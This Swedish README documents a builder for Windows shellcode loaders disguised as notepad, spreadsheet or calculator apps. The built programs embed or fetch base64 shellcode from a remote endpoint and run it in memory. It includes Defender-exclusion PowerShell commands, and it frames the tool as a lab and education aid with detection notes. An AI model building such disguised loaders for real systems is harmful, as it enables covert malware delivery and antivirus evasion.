Byggaren är `build_loader.py`. Startas den utan argument öppnas dess fönster. Med argument bygger den ett program och rapporterar resultatet på kommandoraden.

```bash
python3 build_loader.py --skin notes --out dist/Anteckningar.exe       # anteckningsblocket
python3 build_loader.py --skin sheet --out dist/Kalkylark.exe          # kalkylarket
python3 build_loader.py --skin calc --out dist/Kalkylator.exe          # kalkylatorn
python3 build_loader.py --skin notes --reference --out dist/Anteckningar-reference.exe
python3 build_loader.py --skin notes --payload egen.bin --out dist/Egen.exe   # bara i labbet: en egen last
python3 build_loader.py --skin notes --endpoint http://127.0.0.1:8000/payload --out dist/Egen.exe   # programmet hämtar lasten när det startar
python3 build_loader.py                                              # fönstret
python3 build_loader.py --lang sv --help                             # hjälpmenyn på svenska
python3 build_loader.py --version
```

Varje start skriver ut bannern, utom `--version`. Texterna är engelska som standard och svenska med `--lang sv`. Med `--endpoint` anger en rad reservadressen: `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: <address>`. Inget hämtas när programmet byggs, och det byggda programmet läser `endpoint.txt` innan det använder den adressen. Ett lyckat bygge skriver `[ OK  ] Built <path>`, sedan filens storlek och SHA-256, och avslutas med slutkod 0. Ett felaktigt argument, eller ett fel som användaren kan rätta, skriver `[FAIL ]` och meddelandet och avslutar med slutkod 2 (med `--lang sv` är prefixen `[KLART]` och `[FEL  ]`), och ingenting byggs. Byggaren har inga positionella argument och inga underkommandon. Programmen den bygger tar inga argument.

## Python argparse

`build_loader.py` använder Pythons standardmodul `argparse` för sin kommandorad. Koden står i funktionen `main()`. De här är raderna som spelar roll, oförändrade från källkoden:

```python
    parser = argparse.ArgumentParser(prog=Path(__file__).name, description=help_text(language),
                                     formatter_class=MenuFormatter, epilog=texts["examples"])
    parser.add_argument("--skin", choices=list(SKINS), default="notes", help=texts["skin"])
    parser.add_argument("--out", help=texts["out"])
    parser.add_argument("--payload", help=texts["payload"])
    parser.add_argument("--endpoint", help=texts["endpoint"])
    parser.add_argument("--icon", help=texts["icon"])
    parser.add_argument("--reference", action="store_true", help=texts["reference"])
    parser.add_argument("--lang", choices=list(TEXT), default="en", help=texts["lang"])
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    args = parser.parse_args(arguments)
```

Hjälptexterna för argumenten kommer från `TEXT`, en ordlista med en post per språk. De är engelska som standard och svenska med `--lang sv`: `language_of()` läser `--lang` innan parsern byggs. Tabellen under [Valfria argument](#valfria-argument) ger var och en på engelska.

### ArgumentParser

`argparse.ArgumentParser(prog=..., description=..., formatter_class=..., epilog=...)` skapar parsern. `prog` är filens namn, så att användningsraden alltid säger `build_loader.py`. Beskrivningen är `help_text(language)`: bannern och två meningar om verktyget, som argparse skriver ut under användningsraden. `MenuFormatter` är en `HelpFormatter` som behåller bannerns rader som de är skrivna; argparse skulle annars slå ihop dem till ett stycke. Epilogen innehåller exemplen och skrivs ut efter optionerna. `%(prog)s` på raden för `--version` står för programmets namn.

### add_argument()

Varje anrop definierar ett valfritt argument. Dess nyckelordsargument är reglerna för det argumentet: `choices` ger de tillåtna värdena, `default` ger värdet när argumentet saknas, `action` säger vad som händer när det anges, och `help` är texten i hjälpmenyn. Den fullständiga tabellen över argument och flaggor finns under [Valfria argument](#valfria-argument).

### parse_args()

`parser.parse_args(arguments)` läser listan med argumentsträngar, tillämpar reglerna och returnerar en namespace: `args.skin`, `args.out`, `args.payload`, `args.endpoint`, `args.icon`, `args.reference` och `args.lang`. `arguments` är `sys.argv[1:]`, eller listan som ges till `main()`. Så anropar testerna kommandoraden utan att starta en ny process. Ett felaktigt argument får argparse att skriva ut användningen och en felrad, och avsluta programmet med slutkod 2.

### Positionella argument

Byggaren har inga. Varje värde på kommandoraden hör till en option, så ingenting beror på argumentens ordning.

### Valfria argument

Programmet har inga egna korta flaggor. `-h` är den korta formen av `--help`, som argparse lägger till i varje parser.

| Kort flagga | Lång flagga | Beskrivning | Datatyp | Obligatoriskt | Standardvärde | Tillåtna värden |
| --- | --- | --- | --- | --- | --- | --- |
|  | `--help` | Visar hjälptexten och avslutar | flagga | nej | inget |  |
|  | `--skin` | Vilket program fönstret ser ut som | sträng, ett val | nej | `notes` | `notes`, `sheet`, `calc` |
|  | `--out` | Sökväg till programmet som ska byggas | sökväg | nej | Skalets namn i den aktuella mappen: `Anteckningar.exe`, `Kalkylark.exe` eller `Kalkylator.exe`; med `--reference` samma namn med `-reference` | Ett filnamn som slutar med `.exe` och är 1 till 40 tecken: först en bokstav eller en siffra, sedan bokstäver, siffror, mellanslag, `-` och `_`; inte ett reserverat Windows-enhetsnamn |
|  | `--payload` | Rå shellcode i en `.bin`-fil, bara för labbet. Utan den används demolasten | sökväg | nej | `src/payload_demo.h` | En `.bin`-fil som finns och inte är tom: x64-shellcode i rått format som avslutar sin egen tråd |
|  | `--endpoint` | En REST-endpoint som svarar med JSON: shellcoden i fältet `payload`, i base64. Det byggda programmet läser adressen från `endpoint.txt` bredvid sig vid varje start, och använder den här adressen när den filen saknas eller är ogiltig. När ingen endpoint svarar kör demolasten i filen. Bara för labbet | sträng, en adress | nej | inget: då gäller `--payload`, eller demolasten | Börjar med `http://` eller `https://` och har en värd och en port som är ett tal; högst 2048 tecken, bara ASCII, inga blanksteg, citattecken eller omvända snedstreck; inte tillsammans med `--payload` eller `--reference` |
|  | `--icon` | `.ico`-fil som programmets ikon | sökväg | nej | Skalets egen ikon, `src/icons/<skin>.ico` | En `.ico`-fil som finns |
|  | `--reference` | Bygger referensversionen: samma fönster utan last och shellcode | boolesk flagga | nej | av | på, av |
|  | `--lang` | Språk i hjälpmenyn och meddelandena | sträng, ett val | nej | `en` | `en`, `sv` |
|  | `--version` | Visar versionsnumret och avslutar | flagga | nej | inget |  |

### Booleska flaggor

`--reference` är en boolesk flagga. `action="store_true"` ger den värdet `False` när den saknas och `True` när den anges. Den tar inget värde: `--reference` ensam är hela argumentet. `--version` är också en flagga, med `action="version"`: den skriver ut versionen och avslutar programmet med slutkod 0.

### Standardvärden

Ett standardvärde gör ett argument valfritt. `--skin` har `default="notes"`. `--reference` är `False` enligt reglerna för `store_true`. De andra argumenten får sitt standardvärde i `main()`, efter `parse_args()`, eftersom standardvärdet för `--out` beror på skalet:

```python
        default = DEFAULT_NAMES[args.skin]
        if args.reference:
            default = f"{Path(default).stem}-reference.exe"
        output = Path(args.out or default)
```

Så `python3 build_loader.py` ensam på kommandoraden räcker inte för att bygga: utan argument öppnas fönstret i stället. `python3 build_loader.py --skin sheet` bygger `Kalkylark.exe` i den aktuella mappen.

### Indatavalidering

Fyra lager kontrollerar indatan, var och ett med sitt eget fel. De kontrollerar bara det byggaren behöver: `endpoint.txt` och endpointen själva läses när det byggda programmet startar, inte när det byggs (se [Vad endpointprogrammet gör när det startar](#vad-endpointprogrammet-gör-när-det-startar)):

| Lager | Vad det kontrollerar | Exempel |
| --- | --- | --- |
| argparse | Formen på kommandoraden: ett argument måste vara känt, och `--skin` måste vara ett av sina val | `--skin installer` avvisas: `invalid choice: 'installer' (choose from 'notes', 'sheet', 'calc')` |
| `main()` och `endpoint_url()`, innan något kompileras | `--endpoint` kan inte kombineras med `--payload` eller `--reference`. Adressen måste börja med `http://` eller `https://` och ha en värd; porten måste vara ett tal; högst 2048 tecken, bara ASCII, inga blanksteg, citattecken eller omvända snedstreck. Inget hämtas | `--endpoint ftp://localhost/payload` avvisas med `Endpointen måste vara en http://- eller https://-adress med en värd: ftp://localhost/payload` |
| `build()`, innan något kompileras | Filnamnet: det måste sluta med `.exe`, matcha `^[A-Za-z0-9][A-Za-z0-9 _-]{0,39}$` och inte vara ett reserverat Windows-enhetsnamn som `CON` eller `NUL`. En lastfil eller ikonfil som anges måste finnas, en lastfil får inte vara tom, och `--reference` kan inte kombineras med en last. Kompilatorn måste hittas | `con.exe` avvisas med ett meddelande om filnamnet |
| Kompilatorn | C-filen och resursfilen | En trasig `.ico`-fil får `windres` att misslyckas; de sista raderna i dess utdata visas |

Koden i det tredje lagret:

```python
    if skin not in SKINS:
        raise BuildError(f"Okänt skal: {skin}. Välj bland: {', '.join(SKINS)}.")
    stem = output.stem
    if output.suffix.lower() != ".exe" or not NAME_PATTERN.fullmatch(stem) or stem.lower() in RESERVED_NAMES:
        raise BuildError("Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, "
                         "mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.")
```

Namnet kontrolleras innan kompilatorn startar, så ett dåligt namn skapar aldrig en fil.

### Felhantering

Felen en användare kan rätta är en `BuildError`. `main()` fångar den, skriver ut meddelandet med `[FEL  ]` framför sig (`[FAIL ]` på engelska) och utan en traceback, och returnerar slutkod 2:

```python
    try:
        if args.endpoint and args.payload:
            raise BuildError("Välj antingen --payload eller --endpoint.")
        if args.endpoint and args.reference:
            raise BuildError(REFERENCE_WITH_PAYLOAD)
        endpoint = endpoint_url(args.endpoint) if args.endpoint else None
        if endpoint:
            report("info", f"{texts['endpoint_info']} {endpoint}", language)
        default = DEFAULT_NAMES[args.skin]
        if args.reference:
            default = f"{Path(default).stem}-reference.exe"
        output = Path(args.out or default)
        report("info", f"{texts['building']} {output}", language)
        build(args.skin, output, Path(args.payload) if args.payload else None,
              Path(args.icon) if args.icon else None, reference=args.reference, endpoint=endpoint)
    except BuildError as error:
        report_failure(error, language)
        return 2
    report_built(output, language)
    return 0
```

Det användaren ser, för kommandon som inte kan bygga. Bannern skrivs ut på standardutdata före meddelandet:

| Kommando | Utdata på standardfel |
| --- | --- |
| `python3 build_loader.py --skin installer --out x.exe` | Användningsraderna, sedan `build_loader.py: error: argument --skin: invalid choice: 'installer' (choose from 'notes', 'sheet', 'calc')` |
| `python3 build_loader.py --lang de --help` | Användningsraderna, sedan `build_loader.py: error: argument --lang: invalid choice: 'de' (choose from 'en', 'sv')` |
| `python3 build_loader.py --out x.txt` | `[FAIL ] Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.` |
| `python3 build_loader.py --skin sheet --out con.exe` | Samma meddelande om filnamnet |
| `python3 build_loader.py --lang sv --out x.txt` | `[FEL  ] Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.` |
| `python3 build_loader.py --skin notes --icon finns-inte.ico --out x.exe` | `[FAIL ] Ikonfilen finns inte: finns-inte.ico` |
| `python3 build_loader.py --skin notes --payload finns-inte.bin --out x.exe` | `[FAIL ] Lastfilen finns inte: finns-inte.bin` |
| Med en tom `tom.bin`: `python3 build_loader.py --skin notes --payload tom.bin --out x.exe` | `[FAIL ] Lastfilen är tom.` |
| `python3 build_loader.py --skin notes --payload egen.bin --reference --out x.exe` | `[FAIL ] En referensversion har ingen last. Välj antingen --reference, --payload eller --endpoint.` |
| `python3 build_loader.py --skin notes --payload egen.bin --endpoint http://localhost:8000/payload --out x.exe` | `[FAIL ] Välj antingen --payload eller --endpoint.` |
| `python3 build_loader.py --skin notes --endpoint http://localhost:8000/payload --reference --out x.exe` | `[FAIL ] En referensversion har ingen last. Välj antingen --reference, --payload eller --endpoint.` |
| `python3 build_loader.py --skin notes --endpoint ftp://localhost/payload --out x.exe` | `[FAIL ] Endpointen måste vara en http://- eller https://-adress med en värd: ftp://localhost/payload` |
| `python3 build_loader.py --skin notes --endpoint http://127.0.0.1:abc/payload --out x.exe` | `[FAIL ] Endpointens port är felaktig: http://127.0.0.1:abc/payload` |
| `python3 build_loader.py --skin notes --endpoint http://:8000/payload --out x.exe` | `[FAIL ] Endpointen måste vara en http://- eller https://-adress med en värd: http://:8000/payload` |
| `python3 build_loader.py --skin notes --endpoint "http://127.0.0.1:8000/a b" --out x.exe` | `[FAIL ] Endpointens adress får vara högst 2048 tecken, bara ASCII och inga blanksteg, citattecken eller omvända snedstreck.` |

En endpoint som inte kan nås, som svarar med en annan status än 200, eller som svarar utan JSON och fältet `payload`, är inget fel hos byggaren: det byggda programmet kör då demolasten i filen. Se nästa avsnitt.

I fönstret visas samma meddelande i en dialogruta. Varje fel avslutar med slutkod 2 och bygger ingenting. Själva bygget körs i en tillfällig mapp som tas bort efteråt, även när det misslyckas.

### Vad endpointprogrammet gör när det startar

Ett program byggt med `--endpoint` innehåller reservadressen och demolasten. Dess säkerhetsgräns skiljer sig från de andra programmens: det kontakter en fjärr-endpoint och kör det endpointen svarar, varje gång det startar, och adressen kommer från en fil. Det som fortfarande inte är byggt: en kommandokanal, fjärråtkomst till datorn, något som skickar data från datorn. Förfrågan bär bara User-Agent. Fönstret öppnas först, som alltid. Lasttråden börjar med att läsa `endpoint.txt` i programmets egen mapp: en rad med en `http://`- eller `https://`-adress av ASCII-tecken, högst 2047 tecken. En byteordningsmarkör, och blanksteg och radbrytningar runt adressen, är tillåtna. En saknad fil, eller något annat innehåll, får programmet att använda adressen från bygget, `http://127.0.0.1:8000/payload` i paketet. Sedan skickar tråden en GET till adressen med Windows egna WinHTTP och User-Agent `NorthDetect Loader/0.2.0`, genom maskinens WinHTTP-proxyinställningar. Timeouten är 5 sekunder för namnet, 5 för anslutningen, 10 för förfrågan och 10 för svaret. Högst 16 MiB läses. Svaret måste ha status 200 och vara JSON; programmet tar den första nyckeln som heter `payload` på valfri nivå, som base64, med minst en byte, och kör bytes genom samma fem minnessteg som demolasten. När något misslyckas (inget svar, annan status, inget JSON, inget fält, inte base64, tomt) kör programmet i stället demolasten i filen och säger ingenting om det. `https` med ett certifikat som maskinen inte litar på misslyckas också, och det finns ingen option som ignorerar certifikatfel, medvetet. En felaktig adress i `endpoint.txt` ser ut exakt som ingen endpoint. Det enda tecknet på en nådd endpoint är raden den loggar själv, `[INFO ] <address> GET /payload 200`. Pekar adressen på en maskin som inte svarar kommer reservlasten efter timeouterna; lyssnar ingenting på adressen vägras anslutningen direkt.

### Hjälpmenyn

Hjälpmenyn skrivs av argparse utifrån `help`-texterna i `TEXT`. Det här är den faktiska utdatan från `python3 build_loader.py --lang sv --help`:

```text
usage: build_loader.py [-h] [--skin {notes,sheet,calc}] [--out OUT]
                       [--payload PAYLOAD] [--endpoint ENDPOINT] [--icon ICON]
                       [--reference] [--lang {en,sv}] [--version]

       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows-loader - endast isolerad labb
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors

NorthDetect Loader är en loader för utbildning, säkerhetsforskning och
labbtester med skriftligt tillstånd. Den bygger ett ofarligt
demonstrationsprogram med ett fungerande fönster: anteckningar, ett kalkylark
eller en kalkylator. Demolasten öppnar Kalkylatorn och gör ingenting annat. I
en isolerad labb kan --payload ge en egen last, och --endpoint låta programmet
hämta den från en REST-endpoint som svarar med JSON, när det startar; utan
svar körs demolasten.

options:
  -h, --help            show this help message and exit
  --skin {notes,sheet,calc}
                        vilket program fönstret ska se ut som (standard:
                        notes)
  --out OUT             sökväg till programmet som byggs (standard:
                        programmets namn i aktuell mapp)
  --payload PAYLOAD     rå shellcode i en .bin-fil, endast för isolerad labb.
                        Utan detta används demolasten
  --endpoint ENDPOINT   en REST-endpoint (http:// eller https://) som svarar
                        med JSON, {"payload": "<shellcode i base64>"}. Det
                        byggda programmet hämtar lasten där när det startar,
                        med Windows egna WinHTTP, endast för isolerad labb.
                        Programmet läser endpoint.txt bredvid sig först och
                        använder den här adressen när den filen saknas eller
                        inte håller någon giltig adress. När ingen endpoint
                        svarar körs demolasten i filen i stället
  --icon ICON           .ico-fil som programmets ikon
  --reference           bygg en referensversion: samma fönster, men utan last
                        och shellcode
  --lang {en,sv}        språk i hjälpmenyn och meddelandena (standard: en)
  --version             show program's version number and exit

exempel:
  python build_loader.py --skin notes --out dist/Anteckningar.exe   # anteckningar
  python build_loader.py --skin sheet --reference --out dist/Kalkylark-reference.exe
  python build_loader.py --skin calc --reference --out dist/Kalkylator-reference.exe   # kalkylatorn
  python build_loader.py --payload egen.bin --out dist/Egen.exe   # endast labb: en egen last
  python build_loader.py --endpoint http://localhost:8000/payload --out Egen.exe   # endpoint.txt bredvid programmet läses först
  python build_loader.py                                          # fönstret
```

`python3 build_loader.py --help` ger samma meny på engelska: bannerns tagline, de två meningarna, argumentens texter och `examples:`. Användningsraden, `options:` och texterna för `-h, --help` och `--version` kommer från argparse och är engelska på båda språken. I en terminal är bannern i färg: kompassrosen mörkgrön, LOADER och versionen turkos, NORTHDETECT vit, taglinen gråblå. Utan terminal, eller med `NO_COLOR` satt, finns ingen färgkod. I en terminal som är smalare än 72 tecken blir bannern en rad, `NorthDetect Loader v0.2.0 | endast isolerad labb`.

## Verifierade ofarliga användningsexempel

De här exemplen bygger och startar bara det som finns i det här projektet: referensprogrammen utan någon last, demonstrationsprogrammen med demolasten som öppnar Kalkylatorn, och endpointprogrammet, som byggs i exempel 4 och är det enda programmet i releasen. Det har inte setts fungera på Windows. Varje kommando kördes på Linux 2026-12-15. Ägaren startade demonstrationsprogrammen en gång på en Windows-maskin 2026-12-15: båda öppnade Kalkylatorn, se [Testning](#testning). En egen last hör inte hemma i de här exemplen. Den hör bara hemma i det isolerade labbet, under reglerna i [användarguiden](docs/user-guide.md).

### 1. Bygg referensprogrammen: fönstren utan last

```bash
python3 make_release.py --reference
```

Utdata: bannern, sedan `[ OK  ] Built dist/northdetect-loader-0.2.0-reference-win64.zip` med filens storlek och SHA-256. ZIP-filen innehåller `Anteckningar-reference.exe`, `Kalkylark-reference.exe`, `Kalkylator-reference.exe`, `ui_probe.exe`, en `Readme.txt` och `SHA256SUMS`. Den innehåller ingen shellcode, så den behöver inget undantag i Defender. På en Windows-maskin kontrollerar gränssnittstestet ett referensprogram:

```text
ui_probe.exe Anteckningar-reference.exe notes
ui_probe.exe Kalkylark-reference.exe sheet
ui_probe.exe Kalkylator-reference.exe calc
```

Varje rad som börjar med `PASS` är en kontroll som höll. Den sista raden ger talen.

### 2. Bygg demonstrationsprogrammet

```bash
python3 build_loader.py --skin notes --out dist/Anteckningar.exe
```

Utdata: bannern, sedan `[INFO ] Building dist/Anteckningar.exe` och `[ OK  ] Built dist/Anteckningar.exe` med filens storlek och SHA-256. Demonstrationsprogrammen finns inte i releasen: paketet görs i exempel 4.

### 3. Kör det i ett isolerat Windows-labb

1. **Börja med referensversionen.** Den innehåller ingen last, så gränssnittet kan ses och testas utan något undantag i Defender (exempel 1).
2. **Kopiera filen, paketet eller mappen `windows`** till en isolerad virtuell Windows-maskin som inte har några delade mappar och ingen åtkomst till något du inte har råd att förlora. `Kalkylator.exe` behöver ingenting. För att se lasten komma från en endpoint kör referensendpointen på samma maskin (maskinen behöver Python 3 för den), eller på en annan maskin i labbet med sin adress i `endpoint.txt`.
3. **Lägg till labbmappen i Defenders undantag**, annars tar Defender bort filen. I PowerShell som administratör:
   ```powershell
   Add-MpPreference -ExclusionPath C:\labb
   ```
4. **Starta filen.** Väntat resultat: fönstret öppnas, Kalkylatorn startar och fönstret står kvar tills du stänger det. För `Kalkylator.exe` är det här **inte verifierat:** ägaren öppnade det tidigare bygget, som inte hade någon reservlast, två gånger 2026-12-15; fönstret öppnades och ingen Kalkylator. Det väntade resultatet: kalkylatorfönstret och Windows Kalkylatorn, och med endpointen körande dess rad i endpointens fönster.
5. **Ta bort undantaget när du är klar**, och radera filerna:
   ```powershell
   Remove-MpPreference -ExclusionPath C:\labb
   ```

Den fullständiga guiden med analyssteg, Windows-testchecklistan, väntade observationer och städning: [docs/user-guide.md](docs/user-guide.md).

### 4. Bygg endpointprogrammet

Referensendpointen serverar demolasten som JSON. Starta den och bygg ett program som hämtar sin last från den. Båda kommandona kördes på Linux 2026-12-15:

```bash
python3 endpoint_server.py --port 8765 &
python3 build_loader.py --skin calc --endpoint http://127.0.0.1:8765/payload --out dist/Kalkylator.exe
```

Utdata från det andra kommandot: bannern, sedan `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: http://127.0.0.1:8765/payload`, sedan `[INFO ] Building dist/Kalkylator.exe` och `[ OK  ] Built dist/Kalkylator.exe` med filens storlek och SHA-256. Inget frågas endpointen när programmet byggs. Filen `Kalkylator.exe` innehåller adressen som en UTF-16-sträng, `WINHTTP.dll` i sin importtabell och demolasten en gång, som reservlast.

`python3 make_release.py` gör paketet `dist/northdetect-loader-0.2.0-win64.zip`: `[INFO ] Building Kalkylator.exe`, sedan `[ OK  ] Built` med filens storlek och SHA-256. Paketet innehåller det programmet, `endpoint.txt`, en `Readme.txt` och `SHA256SUMS`. Samma fyra filer finns i mappen `windows` i repot och i paketet på releasesidan.

**Adressen: `endpoint.txt`.** Programmet läser den här filen i sin egen mapp vid varje start. Som den levereras innehåller den en rad, `http://127.0.0.1:8000/payload`. För en endpoint på en annan maskin startar du endpointen där på den maskinens adress, och ändrar raden:

```bash
python3 endpoint_server.py --host 10.0.0.5
```

```text
http://10.0.0.5:8000/payload
```

Inget nytt bygge behövs. Raden måste vara en `http://`- eller `https://`-adress av ASCII-tecken, högst 2047 tecken. Utan filen, eller med något annat innehåll, använder programmet adressen från bygget. Kommandot med `--host` kördes inte: bara `127.0.0.1` testades.

**När programmet startar: inte verifierat.** Det här är vad källkoden gör, inte något som har setts. `Kalkylator.exe` öppnar sitt kalkylatorfönster. Dess lasttråd läser `endpoint.txt`; utan filen frågar den `http://127.0.0.1:8765/payload`. Endpointen svarar med demolasten som JSON och loggar `[INFO ] 127.0.0.1 GET /payload 200`: det är raden att leta efter i labbet. Programmet kör bytes genom samma fem minnessteg som demolasten. När endpointen inte kör kör tråden i stället demolasten i filen, och Windows Kalkylatorn öppnas ändå. I ägarens två körningar av det tidigare bygget, utan reservlast, 2026-12-15 öppnades fönstret och ingen Kalkylator; den andra gången kördes inte endpointen, och orsaken till den första är inte fastställd. En egen endpoint är en egen last: labbreglerna i [användarguiden](docs/user-guide.md) gäller.

## Testning

Kör från projektets rotmapp:

```bash
python3 -m pytest -q
```

| Kontroll | Linux (2026-12-15) | Windows |
| --- | --- | --- |
| Automatiserade tester | 76 godkända, 3 hoppade över | 69 godkända på en Windows-runner hos GitHub; testerna med last kördes inte |
| Tester utan last på en Windows-runner hos GitHub (arbetsflödet "Windows reference tests") | Inte aktuellt | **69 godkända, 10 avmarkerade** 2026-12-16, i körning [49767184399](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49767184399), den andra körningen den dagen: den första avbröts. Tio körningar dagen före. Arbetsflödet startar bara för hand |
| Programmen byggs för de tre skalen och är fönsterprogram (GUI-subsystem) med demolast, sin versionsinformation, sin standardikon och manifestet | Godkänt | Ej kört |
| Ett program byggt utan `--payload` innehåller demolasten, 296 bytes plus avslutande nolla, exakt en gång | Godkänt | Ej kört |
| En egen last bäddas in byte för byte | Godkänt | Ej kört: testet har markeringen `payload` |
| Ett endpointprogram byggs: adressen i UTF-16LE, filnamnet `endpoint.txt`, `WINHTTP.dll` och filfunktionerna importerade, inget `WriteFile`, demolasten exakt en gång som reservlast, de fem stegen närvarande | Godkänt | Godkänt på en Windows-runner hos GitHub |
| Raden i `endpoint.txt`: 14 svar i ren C, lästa av `decode_probe endpoint` | Godkänt, med maskinens egen C-kompilatorn | Godkänt på en Windows-runner hos GitHub |
| Kalkylatorskalet håller sina tangenter, sin display och sina meddelanden | Godkänt | Godkänt på en Windows-runner hos GitHub |
| Kalkylatorn: tjugo tangenter efter sin etikett, `7 + 8 = 15`, `9 × 6 = 54`, `5 ÷ 0` ger ett meddelande, `1,5 − 1 = 0,5`, backsteg, statusradens uttryck, och samma tangenter inmatade på tangentbordet (`ui_probe.exe calc`) | Hoppat över: Windows-program | **Godkänt** på en Windows-runner hos GitHub: 30 kontroller, 0 misslyckade, vid 96 DPI |
| JSON-fältet `payload` och base64 läses i ren C: 19 svar och en last på 300 bytes (20 tester) | Godkänt, med maskinens egen C-kompilatorn | Godkänt på en Windows-runner hos GitHub, med runerns MinGW |
| Sju felaktiga adresser och två förbjudna kombinationer avvisas | Godkänt | Ej kört |
| Endpointprogrammet: `endpoint.txt` läst, en GET med WinHTTP när det startar, svaret kört, eller demolasten när ingenting hämtas | Inte möjligt: Linux har inget sätt att köra det | **Har inte setts köras.** Ägaren öppnade det tidigare bygget, utan reservlast, två gånger 2026-12-15: fönstret öppnades och ingen Kalkylator; den andra gången kördes inte endpointen |
| Manifestet namnger programmet och slår på Windows tema | Godkänt | Godkänt på en Windows-runner hos GitHub |
| Referensprogrammen innehåller ingen shellcode och ingen minnes- eller trådfunktion från loadern | Godkänt | Godkänt på en Windows-runner hos GitHub |
| En egen ikon bäddas in som resurs | Godkänt | Ej kört |
| Referensendpointen svarar med JSON: demolasten i base64 på `/payload`, antalet bytes på `/`, status 404 annars, varje förfrågan loggad | Godkänt | Godkänt på en Windows-runner hos GitHub |
| Kompilatorvarningar för varje skal, för endpointprogrammet och för gränssnittstestet (`-Wall -Wextra`) | Inga | Ej kört |
| Ogiltig indata (okänt skal, felaktiga eller reserverade filnamn, en saknad last- eller ikonfil, en tom last, referens kombinerad med last) avvisas med tydligt meddelande | Godkänt | Godkänt på en Windows-runner hos GitHub |
| Båda release-ZIP:erna innehåller sina filer och `Readme.txt`, och varje värde i `SHA256SUMS` stämmer | Godkänt | Båda paketen: godkänt på en Windows-runner hos GitHub |
| De fyra filerna i `windows/` är samma som i paketet `northdetect-loader-0.2.0-win64.zip`: byte för byte, och varje värde i `SHA256SUMS` stämmer | Godkänt | Samma filer |
| Bygge från en ren, uppackad kopia av projektet | Godkänt | Godkänt: runerns utcheckning av källkoden |
| Byggarens fönster öppnas med alla sina fält | Godkänt, på virtuell display | Ej kört |
| Banner, färger och hjälpmeny: den godkända bilden, en rad i en smal terminal, färgkoder bara i en terminal, båda hjälpmenyerna | Godkänt | Godkänt på en Windows-runner hos GitHub; färgerna i sig ej sedda |
| Maskinkoden oförändrad av förenklingen i version 0.2.0: varje sektion i de fyra programmen lika med ett bygge av det ursprungliga skolprojektets källkod | Godkänt | Samma källkod |
| Gränssnittet i referensprogrammen: titel, menyer, snabbtangenter, statusrad, ikon, layout, skala (`ui_probe.exe`) | Hoppat över: Windows-program | **Godkänt** på en Windows-runner hos GitHub: 24, 21 och 30 kontroller, 0 misslyckade, vid 96 DPI |
| Körning av demonstrationsprogrammen | Inte möjligt | **Startade av ägaren på en Windows-maskin 2026-12-15:** båda öppnar Kalkylatorn. Inget annat är rapporterat. Byggaren skapar dem fortfarande; releasen innehåller dem inte |
| Last och lasttråd jämförda med version 0.1.0 | Oförändrade | Samma källkod |

Kommandon, miljö och fullständiga resultat: [docs/test-results.md](docs/test-results.md). Varje kontroll med sitt resultat för båda systemen: [docs/test-matrix.md](docs/test-matrix.md).

## Säkerhetsöverväganden

### Verktyget kör den last det byggs med

Byggaren bäddar in demolasten från `src/payload_demo.h`, eller bytes i en lastfil som ges med `--payload`. Den kontrollerar inte vad en last gör. Ett program byggt utan `--payload` innehåller demolasten exakt en gång: ett test kontrollerar det för de tre skalen. Ett program byggt med `--payload` innehåller exakt bytes i den filen. Ett program byggt med `--endpoint` innehåller demolasten och frågar endpointen först: det kör vad endpointen än svarar, varje gång det startar, och demolasten när ingenting svaras. Adressen kommer från `endpoint.txt` bredvid programmet. Byggaren själv ger ingen nätverkstrafik. Det byggda programmet öppnar ingen anslutning, oavsett på vilket sätt dess last gavs, utom endpointprogrammet: det läser en fil, `endpoint.txt`, och öppnar en anslutning när det startar. Bygg bara med laster du har genererat själv och förstår, och bara i det isolerade labbet. Tekniken är en loaders teknik, och nästa avsnitt säger vad det innebär.

### Statisk analys och dynamisk analys

**Statisk analys** tittar på filen utan att köra den. I ett byggt program utan `--endpoint` hittar den:

- lasten som raka bytes. Strängen `C:\Windows\System32\calc.exe` går att läsa i filen;
- en importtabell med `VirtualAlloc`, `VirtualProtect` och `CreateThread` bredvid fönsterfunktioner;
- ett PE32+-huvud med GUI-subsystem, ett applikationsmanifest som slår på Windows tema, och ingen digital signatur;
- versionsinformation som namnger decoyn, inte loadern.

Ett referensprogram visar samma bild utan de två första punkterna: inga lastbytes, och ingen minnes- eller trådfunktion bland importerna från programmets egen kod.

Endpointprogrammet visar den första punkten som de andra gör, eftersom det innehåller demolasten en gång, och lägger till adressen och filnamnet `endpoint.txt` som UTF-16-strängar, `WINHTTP.dll`, och filfunktionerna `CreateFileW` och `ReadFile` i importtabellen. Alla är nya indikatorer för det programmet. Det har fortfarande den andra punkten, och en nätverksanslutning till endpointen när det startar. Vilket namn Defender ger det är inte känt: filen har aldrig skannats, och samma detektion som för demonstrationsprogrammen förväntas.

**Dynamisk analys** tittar på programmet medan det kör. I ett program utan `--endpoint` skulle den se:

- en tråd vars startadress ligger i privat minne som programmet självt allokerade, inte i programmet eller i någon DLL;
- en ny process, `calc.exe`, startad av ett program som inte har någon anledning att starta andra program;
- minne som byts från läsa-och-skriva till läsa-och-köra.

Den första listan räcker för en signatursökning. Den andra listan är det beteendebaserad detektion och en analytiker med loggar använder. Ingen av de dynamiska punkterna har testats med övervakningsverktyg i den här labben; de följer av källkoden. För endpointprogrammet har den andra listan en punkt till: en anslutning till endpointen när programmet startar.

### Hur antivirus upptäcker en loader

| Metod | Vad den jämför | Vad den hittar i det här programmet |
| --- | --- | --- |
| Signaturbaserad | Filens bytes och strängar mot kända mönster | Metasploit-shellcoden, lagrad okrypterad. Defender rapporterar `Trojan:Win64/Meterpreter.E`. Endpointprogrammet innehåller samma shellcode, och också `WINHTTP.dll` och adressen som en UTF-16-sträng |
